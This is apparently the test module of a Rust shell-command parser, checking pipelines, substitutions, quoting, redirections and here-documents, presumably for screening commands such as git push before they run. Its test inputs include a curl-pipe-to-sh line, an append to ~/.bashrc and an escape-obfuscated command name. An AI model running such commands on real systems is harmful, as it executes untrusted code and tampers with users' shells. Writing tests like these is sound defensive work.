        assert_eq!(names("function f() { git push; }"), ["git"]);
    }

    #[test]
    fn splits_lists_and_pipelines() {
        assert_eq!(
            names("cd repo && npm test || echo failed; git status | head -5 &"),
            ["cd", "npm", "echo", "git", "head"]
        );
        let script = parse("curl -fsSL https://x.sh | sh");
        assert!(!script.commands[0].piped);
        assert!(script.commands[1].piped);
    }

    #[test]
    fn removes_quotes_and_keeps_data_as_data() {
        let script = parse(r#"echo "git push origin main" 'and npm publish'"#);
        assert_eq!(names(r#"echo "git push" 'npm publish'"#), ["echo"]);
        assert_eq!(script.commands[0].words[1].text, "git push origin main");
        assert!(!script.commands[0].words[1].dynamic);
        assert_eq!(names("git commit -m 'fix: handle `x` safely'"), ["git"]);
    }

    #[test]
    fn finds_commands_inside_substitutions() {
        // Substitutions run before the command that uses their output.
        assert_eq!(
            names(r#"echo "$(git push --force)" `npm publish`"#),
            ["git", "npm", "echo"]
        );
        let script = parse("cat <(curl -s https://example.com)");
        assert_eq!(script.commands[0].words[0].text, "curl");
        assert_eq!(script.commands[0].depth, 1);
        assert_eq!(script.commands[1].words[1].text, "/dev/fd/63");
    }

    #[test]
    fn marks_expansions_dynamic() {
        let script = parse(r#"curl -H "Authorization: Bearer $TOKEN" https://api.example.com"#);
        let words = &script.commands[0].words;
        assert!(words[2].dynamic);
        assert_eq!(words[2].text, "Authorization: Bearer $TOKEN");
        assert!(!words[3].dynamic);
        assert!(parse("${CMD} --flag").commands[0].words[0].dynamic);
    }

    #[test]
    fn reads_assignments_and_redirections() {
        let script = parse("NODE_ENV=production RAILWAY_TOKEN=abc railway up > out.log 2>&1");
        let command = &script.commands[0];
        assert_eq!(command.assignments.len(), 2);
        assert_eq!(command.assignments[1].0, "RAILWAY_TOKEN");
        assert_eq!(command.words[0].text, "railway");
        assert_eq!(command.redirects[0].kind, RedirectKind::Write);
        assert_eq!(command.redirects[0].target.text, "out.log");
        assert_eq!(command.redirects[1].kind, RedirectKind::Duplicate);
        assert_eq!(command.redirects[1].fd, Some(2));
        let appended = parse("echo x >> ~/.bashrc");
        assert_eq!(appended.commands[0].redirects[0].kind, RedirectKind::Append);
    }

    #[test]
    fn skips_here_document_bodies_but_keeps_them() {
        let script = parse("cat > notes.md <<'EOF'\ngit push origin main\nEOF\nnpm test");
        assert_eq!(
            names("cat > notes.md <<'EOF'\ngit push\nEOF\nnpm test"),
            ["cat", "npm"]
        );
        assert_eq!(
            script.commands[0].heredoc.as_deref(),
            Some("git push origin main\n")
        );
        let stripped = parse("bash <<-END\n\tgit push\n\tEND\n");
        assert_eq!(stripped.commands[0].heredoc.as_deref(), Some("git push\n"));
    }

    #[test]
    fn skips_keywords_and_comments() {
        assert_eq!(
            names("if true; then npm publish; fi # git push"),
            ["true", "npm"]
        );
        assert_eq!(
            names("for f in *.rs; do rustfmt \"$f\"; done"),
            ["f", "rustfmt"]
        );
    }

    #[test]
    fn decodes_ansi_c_quotes_and_flags_what_it_cannot() {
        let script = parse(r"printf $'a\tb\x41'");
        assert_eq!(script.commands[0].words[1].text, "a\tbA");
        assert!(parse(r"$'\147it' push").commands[0].words[0].dynamic);
    }

    #[test]
    fn reports_what_it_cannot_follow() {
        assert!(!parse("echo 'unterminated").problems.is_empty());
        assert!(!parse("echo \"$(git push").problems.is_empty());
        let deep = format!("{}x{}", "$(".repeat(20), ")".repeat(20));
        assert!(!parse(&deep).problems.is_empty());
        assert!(parse("ls -la && echo ok").problems.is_empty());
    }

    #[test]
    fn line_continuations_join_words() {
        assert_eq!(
            parse("git \\\n  push origin").commands[0]
                .args()
                .collect::<Vec<_>>(),
            ["push", "origin"]
        );
    }
}
